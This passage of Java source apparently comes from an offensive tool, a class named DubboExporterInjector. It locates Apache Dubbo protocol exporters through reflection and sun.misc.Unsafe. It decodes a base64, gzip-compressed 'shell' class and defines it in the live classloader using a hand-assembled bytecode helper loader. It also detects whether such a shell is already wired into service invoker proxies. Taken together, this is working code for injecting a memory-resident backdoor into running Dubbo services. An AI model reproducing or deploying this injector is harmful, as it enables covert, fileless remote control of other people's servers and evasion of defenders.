                && protocol.getClass().getName().endsWith(".rpc.protocol.dubbo.DubboProtocol");
    }

    private static Object invokeOptionalCompatible(Object target, String name, Object... args) {
        try {
            return invokeCompatible(target, name, args);
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static Object invokeCompatible(Object target, String name, Object[] args) throws Exception {
        if (target == null) {
            throw new IllegalArgumentException("Invocation target is unavailable: " + name);
        }
        Method method = findCompatibleMethod(target.getClass(), name, args);
        if (method == null) {
            throw new NoSuchMethodException(target.getClass().getName() + "." + name);
        }
        try {
            method.setAccessible(true);
            return method.invoke(target, args);
        } catch (InvocationTargetException error) {
            Throwable cause = error.getTargetException();
            if (cause instanceof Exception) {
                throw (Exception) cause;
            }
            throw new RuntimeException(cause);
        }
    }

    private static Method findCompatibleMethod(Class<?> type, String name, Object[] args) {
        Class<?> current = type;
        while (current != null && current != Object.class) {
            Method[] methods = current.getDeclaredMethods();
            for (int i = 0; i < methods.length; i++) {
                Method method = methods[i];
                if (!name.equals(method.getName())
                        || method.getParameterTypes().length != args.length) {
                    continue;
                }
                Class<?>[] parameterTypes = method.getParameterTypes();
                boolean compatible = true;
                for (int p = 0; p < parameterTypes.length; p++) {
                    if (!isCompatibleParameter(parameterTypes[p], args[p])) {
                        compatible = false;
                        break;
                    }
                }
                if (compatible) {
                    return method;
                }
            }
            current = current.getSuperclass();
        }
        return null;
    }

    private static boolean isCompatibleParameter(Class<?> type, Object value) {
        return value == null ? !type.isPrimitive() : !type.isPrimitive() && type.isInstance(value);
    }

    private static List<Object[]> collectExporterEntries(ClassLoader cl) {
        List<Object> protocols = collectProtocols(cl);
        expandProtocolChains(protocols);
        List<Object> ordered = new ArrayList<Object>();
        Set<Object> orderedSeen = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
        for (int i = 0; i < protocols.size(); i++) {
            Object protocol = protocols.get(i);
            if (isDubboProtocol(protocol) && orderedSeen.add(protocol)) {
                ordered.add(protocol);
            }
        }
        for (int i = 0; i < protocols.size(); i++) {
            Object protocol = protocols.get(i);
            if (protocol != null && orderedSeen.add(protocol)) {
                ordered.add(protocol);
            }
        }
        List<Object[]> entries = new ArrayList<Object[]>();
        Set<Object> seenExporters = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
        for (int i = 0; i < ordered.size(); i++) {
            Object protocol = ordered.get(i);
            Set<Object> seenSources = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
            addExporterSource(protocol, protocol, entries, seenExporters, seenSources);
        }
        return entries;
    }

    private static void expandProtocolChains(List<Object> protocols) {
        Set<Object> seen = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
        for (int i = 0; i < protocols.size(); i++) {
            Object value = protocols.get(i);
            if (value != null) {
                seen.add(value);
            }
        }
        for (int i = 0; i < protocols.size(); i++) {
            Object current = protocols.get(i);
            Set<Object> chain = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
            while (current != null && chain.add(current)) {
                if (seen.add(current)) {
                    protocols.add(current);
                }
                current = getFieldValue(current, "protocol");
            }
        }
    }

    private static void addExporterSource(Object protocol, Object source, List<Object[]> entries,
                                          Set<Object> seenExporters, Set<Object> seenSources) {
        if (source == null || !seenSources.add(source)) {
            return;
        }
        addExporterValues(protocol, getFieldValue(source, "exporterMap"),
                entries, seenExporters, seenSources);
        addExporterValues(protocol, getFieldValue(source, "exporters"),
                entries, seenExporters, seenSources);
        addExporterValues(protocol, invokeOptionalCompatible(source, "getExporterMap"),
                entries, seenExporters, seenSources);
        addExporterValues(protocol, invokeOptionalCompatible(source, "getExporters"),
                entries, seenExporters, seenSources);
        Object protocolDelegate = getFieldValue(source, "protocol");
        if (protocolDelegate != null && protocolDelegate != source) {
            addExporterSource(protocol, protocolDelegate, entries, seenExporters, seenSources);
        }
    }

    private static void addExporterValues(Object protocol, Object source, List<Object[]> entries,
                                          Set<Object> seenExporters, Set<Object> seenSources) {
        if (source == null) {
            return;
        }
        if (source instanceof Map) {
            Iterator<?> iterator = ((Map<?, ?>) source).values().iterator();
            while (iterator.hasNext()) {
                addExporterEntry(protocol, iterator.next(), entries, seenExporters);
            }
            return;
        }
        if (source instanceof Collection) {
            Iterator<?> iterator = ((Collection<?>) source).iterator();
            while (iterator.hasNext()) {
                addExporterEntry(protocol, iterator.next(), entries, seenExporters);
            }
            return;
        }
        addExporterSource(protocol, source, entries, seenExporters, seenSources);
    }

    private static void addExporterEntry(Object protocol, Object exporter, List<Object[]> entries,
                                         Set<Object> seenExporters) {
        if (exporter == null || !seenExporters.add(exporter)) {
            return;
        }
        Object[] entry = exporterInvokerEntry(protocol, exporter);
        if (entry == null) {
            return;
        }
        String endpoint = entry[4] == null ? "" : String.valueOf(entry[4]);
        for (int i = 0; i < entries.size(); i++) {
            Object existing = entries.get(i)[4];
            String existingEndpoint = existing == null ? "" : String.valueOf(existing);
            if (endpoint.length() > 0 && endpoint.equals(existingEndpoint)) {
                return;
            }
        }
        entries.add(entry);
    }

    private static Object[] exporterInvokerEntry(Object protocol, Object exporter) {
        Object holder = exporter;
        Set<Object> seen = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
        while (holder != null && seen.add(holder)) {
            Field invokerField = findField(holder.getClass(), "invoker");
            if (invokerField != null) {
                try {
                    Object invoker = readField(holder, invokerField);
                    if (invoker == null) {
                        return null;
                    }
                    Object url = invokeOptionalCompatible(invoker, "getUrl");
                    if (url == null) {
                        url = invokeOptionalCompatible(exporter, "getUrl");
                    }
                    return new Object[]{protocol, holder, invokerField, invoker, url};
                } catch (Throwable ignored) {
                    return null;
                }
            }
            holder = getFieldValue(holder, "exporter");
        }
        return null;
    }

    private static Method findMethod(Class<?> type, String name) {
        try {
            return type.getMethod(name, new Class[0]);
        } catch (Throwable ignored) {
            return null;
        }
    }

    private Object loadShell(ClassLoader cl) throws Exception {
        Class<?> shellClass = findExistingActiveShellClass(cl, getClassName());
        if (shellClass == null) {
            try {
                shellClass = cl.loadClass(getClassName());
            } catch (Throwable ignored) {
                byte[] raw = gzipDecompress(Base64.getDecoder().decode(getBase64String()));
                shellClass = defineShellClass(cl, raw);
            }
        }
        return shellClass.newInstance();
    }

    private Class<?> defineShellClass(ClassLoader parent, byte[] raw) throws Exception {
        try {
            Method defineClass = ClassLoader.class.getDeclaredMethod("defineClass",
                    new Class[]{String.class, byte[].class, Integer.TYPE, Integer.TYPE});
            defineClass.setAccessible(true);
            return (Class<?>) defineClass.invoke(parent,
                    new Object[]{getClassName(), raw, Integer.valueOf(0), Integer.valueOf(raw.length)});
        } catch (Throwable ignored) {
        }
        return defineShellClassWithHelper(parent, raw);
    }

    private Class<?> defineShellClassWithHelper(ClassLoader parent, byte[] raw) throws Exception {
        String baseName = getClass().getName();
        LinkageError linkageError = null;
        for (int attempt = 0; attempt < 32; attempt++) {
            int sequence;
            synchronized (DubboExporterInjector.class) {
                sequence = ++loaderSeq;
            }
            String helperName = (baseName + "$L" + sequence).replace('.', '/');
            try {
                byte[] helperBytes = buildLoaderHelper(helperName);
                Class<?> helperClass = defineHelperClass(helperBytes);
                ClassLoader helperLoader = (ClassLoader) helperClass
                        .getConstructor(new Class[]{ClassLoader.class})
                        .newInstance(new Object[]{parent});
                try {
                    Method define = helperClass.getMethod("d",
                            new Class[]{String.class, byte[].class});
                    return (Class<?>) define.invoke(helperLoader,
                            new Object[]{getClassName(), raw});
                } catch (InvocationTargetException error) {
                    Throwable cause = error.getTargetException();
                    if (cause instanceof LinkageError) {
                        Class<?> existing = loadExistingClass(helperLoader, getClassName());
                        if (existing == null) {
                            existing = loadExistingClass(parent, getClassName());
                        }
                        if (existing != null) {
                            return existing;
                        }
                        linkageError = (LinkageError) cause;
                        continue;
                    }
                    throw asException(cause);
                }
            } catch (LinkageError error) {
                Class<?> existing = loadExistingClass(parent, getClassName());
                if (existing != null) {
                    return existing;
                }
                linkageError = error;
            }
        }
        if (linkageError != null) {
            throw linkageError;
        }
        throw new IllegalStateException("Unable to define Dubbo shell class");
    }

    private static Class<?> defineHelperClass(byte[] helperBytes) throws Exception {
        Object lookup = MethodHandles.lookup();
        Method defineClass = lookup.getClass().getMethod("defineClass",
                new Class[]{byte[].class});
        try {
            return (Class<?>) defineClass.invoke(lookup, new Object[]{helperBytes});
        } catch (InvocationTargetException error) {
            Throwable cause = error.getTargetException();
            if (cause instanceof LinkageError) {
                throw (LinkageError) cause;
            }
            throw asException(cause);
        }
    }

    private static Class<?> loadExistingClass(ClassLoader cl, String className) {
        if (cl == null) {
            return null;
        }
        try {
            return cl.loadClass(className);
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static byte[] buildLoaderHelper(String internalName) throws IOException {
        ByteArrayOutputStream buffer = new ByteArrayOutputStream();
        DataOutputStream out = new DataOutputStream(buffer);
        out.writeInt(0xCAFEBABE);
        out.writeShort(0);
        out.writeShort(49);
        out.writeShort(16);
        out.writeByte(1);
        out.writeUTF(internalName);
        out.writeByte(7);
        out.writeShort(1);
        out.writeByte(1);
        out.writeUTF("java/lang/ClassLoader");
        out.writeByte(7);
        out.writeShort(3);
        out.writeByte(1);
        out.writeUTF("<init>");
        out.writeByte(1);
        out.writeUTF("(Ljava/lang/ClassLoader;)V");
        out.writeByte(12);
        out.writeShort(5);
        out.writeShort(6);
        out.writeByte(10);
        out.writeShort(4);
        out.writeShort(7);
        out.writeByte(1);
        out.writeUTF("d");
        out.writeByte(1);
        out.writeUTF("(Ljava/lang/String;[B)Ljava/lang/Class;");
        out.writeByte(1);
        out.writeUTF("Code");
        out.writeByte(1);
        out.writeUTF("defineClass");
        out.writeByte(1);
        out.writeUTF("(Ljava/lang/String;[BII)Ljava/lang/Class;");
        out.writeByte(12);
        out.writeShort(12);
        out.writeShort(13);
        out.writeByte(10);
        out.writeShort(4);
        out.writeShort(14);
        out.writeShort(0x0021);
        out.writeShort(2);
        out.writeShort(4);
        out.writeShort(0);
        out.writeShort(0);
        out.writeShort(2);
        out.writeShort(0x0001);
        out.writeShort(5);
        out.writeShort(6);
        out.writeShort(1);
        out.writeShort(11);
        out.writeInt(18);
        out.writeShort(2);
        out.writeShort(2);
        out.writeInt(6);
        out.write(new byte[]{
                (byte) 0x2a, (byte) 0x2b, (byte) 0xb7, 0x00, 0x08, (byte) 0xb1
        });
        out.writeShort(0);
        out.writeShort(0);
        out.writeShort(0x0001);
        out.writeShort(9);
        out.writeShort(10);
        out.writeShort(1);
        out.writeShort(11);
        out.writeInt(22);
        out.writeShort(5);
        out.writeShort(3);
        out.writeInt(10);
        out.write(new byte[]{
                (byte) 0x2a, (byte) 0x2b, (byte) 0x2c, 0x03, (byte) 0x2c,
                (byte) 0xbe, (byte) 0xb6, 0x00, 0x0f, (byte) 0xb0
        });
        out.writeShort(0);
        out.writeShort(0);
        out.writeShort(0);
        out.flush();
        return buffer.toByteArray();
    }

    private static Class<?> findExistingActiveShellClass(ClassLoader cl, String shellClassName) {
        if (shellClassName == null || shellClassName.length() == 0) {
            return null;
        }
        List<Object[]> entries = collectExporterEntries(cl);
        for (int i = 0; i < entries.size(); i++) {
            Object[] entry = entries.get(i);
            if (isInternalBridgeExporter(entry[4])) {
                continue;
            }
            Object current = entry[3];
            Set<Object> seen = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
            int depth = 0;
            while (current != null && seen.add(current) && depth++ < 64) {
                if (Proxy.isProxyClass(current.getClass())) {
                    InvocationHandler handler = Proxy.getInvocationHandler(current);
                    Object activeShell = invokeOptional(handler, "getShellComponent");
                    if (activeShell == null) {
                        activeShell = getFieldValue(handler, "shell");
                    }
                    if (activeShell != null && shellClassName.equals(activeShell.getClass().getName())) {
                        return activeShell.getClass();
                    }
                    current = handlerDelegate(handler);
                    continue;
                }
                Field field = downstreamField(current);
                if (field == null) {
                    break;
                }
                try {
                    current = readField(current, field);
                } catch (Throwable ignored) {
                    break;
                }
            }
        }
        return null;
    }

    private static Exception asException(Throwable error) {
        return error instanceof Exception ? (Exception) error : new RuntimeException(error);
    }

    private static List<Object> collectProtocols(ClassLoader cl) {
        List<Object> protocols = new ArrayList<Object>();
        Set<Object> seen = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
        for (int i = 0; i < PROTOCOL_CLASSES.length; i++) {
            try {
                Class<?> protocolClass = Class.forName(PROTOCOL_CLASSES[i], false, cl);
                Method[] methods = protocolClass.getDeclaredMethods();
                for (int m = 0; m < methods.length; m++) {
                    Method method = methods[m];
                    if (Modifier.isStatic(method.getModifiers()) && method.getParameterTypes().length == 0
                            && protocolClass.isAssignableFrom(method.getReturnType())) {
                        method.setAccessible(true);
                        Object instance = method.invoke(null, new Object[0]);
                        if (instance != null && seen.add(instance)) {
                            protocols.add(instance);
                        }
                    }
                }
            } catch (Throwable ignored) {
            }
        }
        collectFromExtensionLoaders(cl, protocols, seen);
        return protocols;
    }

    private static void collectFromExtensionLoaders(ClassLoader cl, List<Object> protocols, Set<Object> seen) {
        String[] loaderNames = new String[]{
                "org.apache.dubbo.common.extension.ExtensionLoader",
                "com.alibaba.dubbo.common.extension.ExtensionLoader"
        };
        String[] protocolInterfaces = new String[]{
                "org.apache.dubbo.rpc.Protocol",
                "com.alibaba.dubbo.rpc.Protocol"
        };
        for (int i = 0; i < loaderNames.length; i++) {
            try {
                Class<?> loaderClass = Class.forName(loaderNames[i], false, cl);
                Class<?> protocolInterface = Class.forName(protocolInterfaces[i], false, cl);
                Object globalLoader = loaderClass.getMethod("getExtensionLoader", new Class[]{Class.class})
                        .invoke(null, new Object[]{protocolInterface});
                collectCachedInstances(globalLoader, protocols, seen);
                List<Object> scopes = collectScopes(cl);
                for (int s = 0; s < scopes.size(); s++) {
                    try {
                        Object loader = scopes.get(s).getClass()
                                .getMethod("getExtensionLoader", new Class[]{Class.class})
                                .invoke(scopes.get(s), new Object[]{protocolInterface});
                        collectCachedInstances(loader, protocols, seen);
                    } catch (Throwable ignored) {
                    }
                }
            } catch (Throwable ignored) {
            }
        }
    }

    private static void collectCachedInstances(Object loader, List<Object> protocols, Set<Object> seen) {
        Object cached = getFieldValue(loader, "cachedInstances");
        if (!(cached instanceof Map)) {
            return;
        }
        Iterator<?> iterator = ((Map<?, ?>) cached).values().iterator();
        while (iterator.hasNext()) {
            Object holder = iterator.next();
            Object value = getFieldValue(holder, "value");
            if (value == null) {
                value = holder;
            }
            if (value != null && seen.add(value)) {
                protocols.add(value);
            }
        }
    }

    private static List<Object> collectScopes(ClassLoader cl) {
        List<Object> scopes = new ArrayList<Object>();
        Set<Object> seen = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
        try {
            Class<?> frameworkClass = Class.forName("org.apache.dubbo.rpc.model.FrameworkModel", false, cl);
            Object instances = frameworkClass.getMethod("getAllInstances", new Class[0])
                    .invoke(null, new Object[0]);
            if (instances instanceof Collection) {
                Iterator<?> iterator = ((Collection<?>) instances).iterator();
                while (iterator.hasNext()) {
                    collectScopeTree(iterator.next(), scopes, seen);
                }
            }
        } catch (Throwable ignored) {
        }
        return scopes;
    }

    private static void collectScopeTree(Object scope, List<Object> scopes, Set<Object> seen) {
        if (scope == null || !seen.add(scope)) {
            return;
        }
        scopes.add(scope);
        collectNestedScopes(invokeOptional(scope, "getAllApplicationModels"), scopes, seen);
        collectNestedScopes(invokeOptional(scope, "getApplicationModels"), scopes, seen);
        collectNestedScopes(invokeOptional(scope, "getModuleModels"), scopes, seen);
        collectNestedScopes(invokeOptional(scope, "getPubModuleModels"), scopes, seen);
        collectScopeTree(invokeOptional(scope, "defaultApplication"), scopes, seen);
        collectScopeTree(invokeOptional(scope, "getDefaultModule"), scopes, seen);
        collectScopeTree(invokeOptional(scope, "getInternalModule"), scopes, seen);
        collectScopeTree(invokeOptional(scope, "getInternalApplicationModel"), scopes, seen);
    }

    private static void collectNestedScopes(Object values, List<Object> scopes, Set<Object> seen) {
        if (!(values instanceof Collection)) {
            return;
        }
        Iterator<?> iterator = ((Collection<?>) values).iterator();
        while (iterator.hasNext()) {
            collectScopeTree(iterator.next(), scopes, seen);
        }
    }

    private static Object invokeOptional(Object target, String name) {
        if (target == null) {
            return null;
        }
        try {
            return target.getClass().getMethod(name, new Class[0]).invoke(target, new Object[0]);
        } catch (Throwable ignored) {
            return null;
        }
    }

    private ClassLoader findDubboClassLoader() {
        ClassLoader context = Thread.currentThread().getContextClassLoader();
        if (hasDubboClasses(context)) {
            return context;
        }
        Set<Thread> threads = Thread.getAllStackTraces().keySet();
        for (Thread thread : threads) {
            if (thread == null) {
                continue;
            }
            if (hasDubboClasses(thread.getContextClassLoader())) {
                return thread.getContextClassLoader();
            }
            if (hasDubboClasses(thread.getClass().getClassLoader())) {
                return thread.getClass().getClassLoader();
            }
        }
        ClassLoader self = getClass().getClassLoader();
        return hasDubboClasses(self) ? self : null;
    }

    private static boolean hasDubboClasses(ClassLoader loader) {
        if (loader == null) {
            return false;
        }
        for (int i = 0; i < INVOKER_INTERFACES.length; i++) {
            try {
                Class.forName(INVOKER_INTERFACES[i], false, loader);
                return true;
            } catch (Throwable ignored) {
            }
        }
        return false;
    }

    private static Class<?> resolveInvokerInterface(Object invoker, ClassLoader cl) {
        for (int i = 0; i < INVOKER_INTERFACES.length; i++) {
            try {
                Class<?> candidate = Class.forName(INVOKER_INTERFACES[i], false, cl);
                if (candidate.isInstance(invoker)) {
                    return candidate;
                }
            } catch (Throwable ignored) {
            }
        }
        return null;
    }

    private static Field findField(Class<?> type, String name) {
        Class<?> current = type;
        while (current != null && current != Object.class) {
            try {
                return current.getDeclaredField(name);
            } catch (NoSuchFieldException ignored) {
                current = current.getSuperclass();
            }
        }
        return null;
    }

    private static Object getFieldValue(Object target, String name) {
        if (target == null) {
            return null;
        }
        Field field = findField(target.getClass(), name);
        if (field == null) {
            return null;
        }
        try {
            return readField(target, field);
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static Object readField(Object target, Field field) throws Exception {
        try {
            field.setAccessible(true);
            return field.get(target);
        } catch (Throwable error) {
            return readWithUnsafe(target, field);
        }
    }

    private static Object readWithUnsafe(Object target, Field field) throws Exception {
        Class<?> unsafeType = Class.forName("sun.misc.Unsafe");
        Field theUnsafe = unsafeType.getDeclaredField("theUnsafe");
        theUnsafe.setAccessible(true);
        Object unsafe = theUnsafe.get(null);
        Object base = target;
        long offset;
        if (Modifier.isStatic(field.getModifiers())) {
            base = unsafeType.getMethod("staticFieldBase", new Class[]{Field.class})
                    .invoke(unsafe, new Object[]{field});
            offset = ((Long) unsafeType.getMethod("staticFieldOffset", new Class[]{Field.class})
                    .invoke(unsafe, new Object[]{field})).longValue();
        } else {
            offset = ((Long) unsafeType.getMethod("objectFieldOffset", new Class[]{Field.class})
                    .invoke(unsafe, new Object[]{field})).longValue();
        }
        return unsafeType.getMethod("getObject", new Class[]{Object.class, Long.TYPE})
                .invoke(unsafe, new Object[]{base, Long.valueOf(offset)});
    }

    private static void writeField(Object target, Field field, Object value) throws Exception {
        try {
            field.setAccessible(true);
            field.set(target, value);
            return;
        } catch (Throwable ignored) {
        }
        Class<?> unsafeType = Class.forName("sun.misc.Unsafe");
        Field theUnsafe = unsafeType.getDeclaredField("theUnsafe");
        theUnsafe.setAccessible(true);
        Object unsafe = theUnsafe.get(null);
        Object base = target;
        long offset;
        if (Modifier.isStatic(field.getModifiers())) {
            base = unsafeType.getMethod("staticFieldBase", new Class[]{Field.class})
                    .invoke(unsafe, new Object[]{field});
            offset = ((Long) unsafeType.getMethod("staticFieldOffset", new Class[]{Field.class})
                    .invoke(unsafe, new Object[]{field})).longValue();
        } else {
            offset = ((Long) unsafeType.getMethod("objectFieldOffset", new Class[]{Field.class})
                    .invoke(unsafe, new Object[]{field})).longValue();
        }
        unsafeType.getMethod("putObject", new Class[]{Object.class, Long.TYPE, Object.class})
                .invoke(unsafe, new Object[]{base, Long.valueOf(offset), value});
    }

    private static byte[] gzipDecompress(byte[] data) throws IOException {
        ByteArrayOutputStream output = new ByteArrayOutputStream();
        GZIPInputStream input = new GZIPInputStream(new ByteArrayInputStream(data));
        try {
            byte[] buffer = new byte[4096];
            int count;
            while ((count = input.read(buffer)) >= 0) {
                output.write(buffer, 0, count);
            }
        } finally {
            input.close();
        }
        return output.toByteArray();
    }
}
